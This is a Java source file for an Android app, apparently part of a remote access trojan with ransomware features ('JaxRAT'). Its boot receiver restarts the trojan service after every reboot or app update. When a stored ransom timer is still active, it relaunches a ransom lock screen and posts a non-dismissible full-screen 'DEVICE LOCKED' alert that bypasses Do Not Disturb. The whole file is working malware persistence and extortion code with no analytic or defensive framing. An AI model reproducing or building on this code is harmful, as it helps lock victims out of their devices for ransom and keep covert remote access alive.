package com.ezax.agent;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Build;
import android.util.Log;
import androidx.core.app.NotificationCompat;

public class BootReceiver extends BroadcastReceiver {
    private static final String TAG = "JXR_BOOT";

    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent == null || intent.getAction() == null) return;
        String action = intent.getAction();
        boolean boot = Intent.ACTION_BOOT_COMPLETED.equals(action)
                || "android.intent.action.QUICKBOOT_POWERON".equals(action)
                || "com.htc.intent.action.QUICKBOOT_POWERON".equals(action)
                || Intent.ACTION_MY_PACKAGE_REPLACED.equals(action);
        if (!boot) return;

        Log.d(TAG, "boot received: " + action);

        try {
            Intent serviceIntent = new Intent(context, JaxRATService.class);
            serviceIntent.putExtra("boot_start", true);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(serviceIntent);
            } else {
                context.startService(serviceIntent);
            }
        } catch (Exception e) { Log.e(TAG, "service start fail", e); }

        // Re-arm ransom independen dari service
        try {
            SharedPreferences p = context.getSharedPreferences("JaxPrefs", Context.MODE_PRIVATE);
            boolean active = p.getBoolean("ransom_active", false);
            long endTs = p.getLong("ransom_end_ts", 0);
            Log.d(TAG, "ransom_active=" + active + " endTs=" + endTs + " now=" + System.currentTimeMillis());
            if (active && endTs > System.currentTimeMillis()) {
                try {
                    Intent ri = new Intent(context, RansomLockActivity.class);
                    ri.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                    context.startActivity(ri);
                    Log.d(TAG, "startActivity attempted");
                } catch (Exception e) { Log.e(TAG, "startActivity fail", e); }

                try { postRansomNotification(context); Log.d(TAG, "notif posted"); }
                catch (Exception e) { Log.e(TAG, "notif fail", e); }
            }
        } catch (Exception e) { Log.e(TAG, "rearm check fail", e); }
    }

    private static void postRansomNotification(Context context) {
        try {
            NotificationManager nm = (NotificationManager) context.getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            String chId = "JaxRansom_Alert";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel ch = new NotificationChannel(chId, "JXR Ransom Alert", NotificationManager.IMPORTANCE_HIGH);
                ch.setBypassDnd(true);
                ch.setLockscreenVisibility(Notification.VISIBILITY_PUBLIC);
                nm.createNotificationChannel(ch);
            }
            Intent ai = new Intent(context, RansomLockActivity.class);
            ai.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) flags |= PendingIntent.FLAG_IMMUTABLE;
            PendingIntent pi = PendingIntent.getActivity(context, 999, ai, flags);
            Notification n = new NotificationCompat.Builder(context, chId)
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .setContentTitle("DEVICE LOCKED")
                    .setContentText("Tap untuk membuka lock screen")
                    .setPriority(NotificationCompat.PRIORITY_MAX)
                    .setCategory(NotificationCompat.CATEGORY_ALARM)
                    .setFullScreenIntent(pi, true)
                    .setAutoCancel(false)
                    .setOngoing(true)
                    .build();
            nm.notify(999, n);
        } catch (Exception e) { Log.e(TAG, "postRansomNotification fail", e); }
    }
}
